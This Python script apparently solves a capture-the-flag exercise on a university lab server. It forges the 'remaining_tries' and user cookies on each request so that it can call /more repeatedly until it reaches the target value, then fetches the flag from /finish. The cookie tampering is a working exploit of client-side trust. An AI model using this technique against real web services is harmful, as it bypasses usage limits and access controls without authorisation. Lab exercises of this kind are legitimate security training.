import requests
import re

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25054
link = f"{SERVER}:{PORT}"
DOMAIN = 'mustard.stt.rnl.tecnico.ulisboa.pt'


def set_initial_cookies(user_id, tries):
    jar = requests.cookies.RequestsCookieJar()
    jar.set('user', user_id, domain=DOMAIN)
    jar.set('remaining_tries', str(tries), domain=DOMAIN)
    return jar


def call_more(session, cookies):
    resp = session.get(link + "/more", cookies=cookies)
    new_cookies = requests.cookies.RequestsCookieJar()
    new_cookies.set('remaining_tries', '1', domain=DOMAIN)
    return resp, new_cookies


def extract_numbers(text):
    # response can be:
    # 'This game is simple. Ask for numbers until you get to your target 100.<br>Your current value is: 0<br>You can ask for 1 more numbers.<br>Call /more to ask for numbers<br>Call /finish once you are done'
    # or
    # 'Here you have: 3<br>Your target is: 100<br>Your current value is: 3<br>'
    target_match = re.search(r"Your target is:\s*(\d+)", text)
    if not target_match:
        target_match = re.search(r"target\s+(\d+)", text)

    curr_match = re.search(r"current value is:\s*(-?\d+)", text)
    if not target_match or not curr_match:
        raise ValueError("Could not parse numbers from server response.")

    target = int(target_match.group(1))
    curr = int(curr_match.group(1))
    return target, curr


s = requests.Session()
s.get(link)
cookies = set_initial_cookies("4859660518952770", 1)

while True:
    resp, cookies = call_more(s, cookies)
    print("Cookies:", cookies)
    print("Response:", resp.text)

    target, curr = extract_numbers(resp.text)
    if curr == target:
        print("Both values are equal!")
        final = s.get(link + "/finish", cookies=cookies)
        print("FLAG:", final.text)
        break
